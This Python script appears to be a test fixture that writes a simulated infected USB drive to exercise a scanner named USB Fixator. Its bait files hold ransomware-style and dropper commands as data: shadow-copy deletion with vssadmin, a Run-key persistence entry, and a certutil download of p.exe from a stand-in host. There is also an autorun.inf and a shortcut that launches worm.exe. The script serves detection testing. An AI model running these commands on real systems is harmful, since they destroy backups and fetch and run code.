#!/usr/bin/env python3
"""Generate a SIMULATED infected USB drive for safely testing USB Fixator.

Everything it writes is harmless dummy data. The only real-content file is the
industry-standard EICAR antivirus TEST string, which every AV vendor agrees is
a safe, non-malicious test file.

Quick scan finds 8 threats; DEEP SCAN adds 3 more:
    evil_driver.bat   (ransomware-style script content)
    song.mp3          (executable hidden with a media extension, MZ header)
    package.zip       (archive containing a .bat dropper)

Usage:
    python tools/make_test_usb.py C:\\temp\\fakeusb      (Windows)
    python tools/make_test_usb.py /tmp/fakeusb           (Linux/macOS)
"""
from __future__ import annotations

import argparse
import os
import subprocess
from pathlib import Path

EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0)


def make(dest: str) -> Path:
    root = Path(dest)
    root.mkdir(parents=True, exist_ok=True)

    def w(name: str, data: bytes) -> Path:
        p = root / name
        p.write_bytes(data)
        return p

    # 1. malicious autorun.inf (simulated content, launches setup.exe)
    w("autorun.inf",
      b"[autorun]\r\nopen=setup.exe\r\nshellexecute=setup.exe\r\n"
      b"icon=setup.exe,0\r\nlabel=USB Disk\r\n")
    # 2. the program autorun.inf points to
    w("setup.exe", b"MZ" + b"USB Fixator simulated worm payload (harmless dummy bytes). " * 32)
    # 3. double-extension executable disguised as a photo
    w("photo.jpg.exe", b"This is NOT a real program - simulated masqueraded executable.")
    # 4. folder + its folder.exe mimic
    (root / "Vacation").mkdir(exist_ok=True)
    w("Vacation/beach.jpg", b"\xff\xd8\xff\xe0 fake jpeg bytes")
    w("Vacation.exe", b"Simulated folder-worm copy (harmless dummy bytes).")
    # 5. hidden folder with copies (worm concealment)
    hidden_name = "hidden_photos" if os.name == "nt" else ".hidden_photos"
    (root / hidden_name).mkdir(exist_ok=True)
    w(f"{hidden_name}/img.jpg", b"fake jpeg bytes")
    if os.name == "nt":
        subprocess.run(["attrib", "+s", "+h", str(root / hidden_name)],
                       check=False, creationflags=NO_WINDOW)
    # 6. shortcut-virus .lnk
    w("My Documents.lnk",
      b"L\x00\x00\x00\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
      b"cmd.exe /c start worm.exe & start real_folder\x00")
    # 7. masquerading executable
    w("svchost.exe", b"Simulated Windows-binary masquerade (harmless dummy bytes).")
    # 8. EICAR standard AV test file (real content, industry-standard, harmless)
    w("eicar_test.txt", EICAR.encode("ascii"))
    # 9. benign file (must NOT be flagged)
    w("readme.txt", b"This fake USB drive exists to test USB Fixator safely. Nothing here is malicious.")

    # ---- DEEP SCAN bait (only found with --deep / the DEEP SCAN button) ----
    # 10. script with ransomware-style content (vssadmin delete shadows)
    w("evil_driver.bat",
      b"@echo off\r\n"
      b"vssadmin delete shadows /all /quiet\r\n"
      b"wscript.exe update.vbs\r\n"
      b"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d worm.exe\r\n")
    # 11. executable disguised as a media file (MZ header, .mp3 extension)
    w("song.mp3", b"MZ" + b"simulated PE payload hidden behind a media extension (harmless). " * 16)
    # 12. archive carrying a dropper script
    import zipfile
    with zipfile.ZipFile(root / "package.zip", "w") as zf:
        zf.writestr("docs/readme.txt", "harmless")
        zf.writestr("run.bat", b"wscript.exe payload.vbs\r\ncertutil -urlcache -f http://x/p.exe p.exe\r\n")
    # 13. second benign file (must NOT be flagged)
    w("notes.txt", b"Shopping list: bread, milk, coffee.")

    print(f"Simulated infected USB created at: {root}")
    print("  Quick scan: 8 threats   |   DEEP SCAN: 11 threats")
    print("  (all files are harmless dummies; eicar_test.txt is the standard AV test string)")
    return root


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("dest", help="folder to create the fake USB in")
    args = ap.parse_args()
    make(args.dest)
